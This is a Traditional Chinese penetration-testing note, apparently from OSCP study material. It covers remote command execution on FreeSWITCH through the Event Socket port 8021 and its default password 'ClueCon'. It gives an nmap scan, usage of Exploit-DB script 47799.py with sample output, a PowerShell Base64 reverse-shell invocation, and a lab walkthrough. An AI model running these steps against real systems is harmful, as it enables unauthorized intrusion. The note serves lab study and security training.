# 💥 FreeSWITCH Event Socket 遠端代碼執行 (freeswitch-rce)

本文件說明 FreeSWITCH Event Socket 控制埠未授權訪問與遠端代碼執行漏洞 (mod_event_socket RCE) 的成因與利用技巧。

---

## 🔍 漏洞成因與原理

**FreeSWITCH** 是一個開源的軟交換與電話系統平台。它預設載入了 `mod_event_socket` 模組，並開啟了 `8021` 控制連接埠（Event Socket）。

Event Socket 預設配置了密碼 `ClueCon` 用於管理員認證。如果管理員未修改此預設密碼，且該 8021 控制端口暴露於網絡接口，任何攻擊者都可以通過該端口使用預設憑證登入。

登入後，利用 FreeSWITCH 內建的 API 擴充接口（如 `system` 或其他控制接口），攻擊者可直接執行作業系統的任意指令，取得運行 FreeSWITCH 服務的系統權限（在 Windows 下通常為本機使用者，在 Linux 下為 freeswitch 帳戶）。

---

## 🛠️ 常見利用與繞過技巧

### 1. 漏洞檢測 / 資訊收集
*   **Port 掃描**：
    檢查目標是否開放 `8021` port。
    ```bash
    nmap -Pn -p 8021 -sVC <TARGET_IP>
    ```
    *若看見服務名稱為 `freeswitch-event` 或 `FreeSWITCH mod_event_socket`，即代表該服務開啟。*

---

### 2. 基本利用方法 (RCE)
1. **使用開源 Python 漏洞利用程式 (例如 Exploit-DB 47799.py)**：
   *   **基礎 RCE 測試**（驗證執行權限）：
       ```bash
       python2 47799.py <TARGET_IP> whoami
       # 回傳範例：oscp\chris
       ```
   *   **確認當前路徑**：
       ```bash
       python2 47799.py <TARGET_IP> "cd"
       # 回傳範例：C:\Program Files\FreeSWITCH
       ```

2. **執行反彈 Shell 載荷**：
   *   針對 Windows 目標，可將 Powershell Base64 編碼的反彈 Shell 作為參數傳入：
       ```bash
       python2 47799.py <TARGET_IP> "powershell -e <BASE64_PAYLOAD>"
       ```

---

# 實戰關聯
*   **靶機應用實例**：
    *   [[OSCP-B]]（在 192.168.x.151 Windows 獨立主機上，使用 `nmap` 掃描發現開放 8021 port 運行 FreeSWITCH。利用 Python 漏洞利用腳本 `47799.py` 傳入編碼後的 Powershell 反彈 Shell 載荷成功連回 reverse shell，取得本機 `oscp\chris` 權限 Shell 及 `local.txt`）。
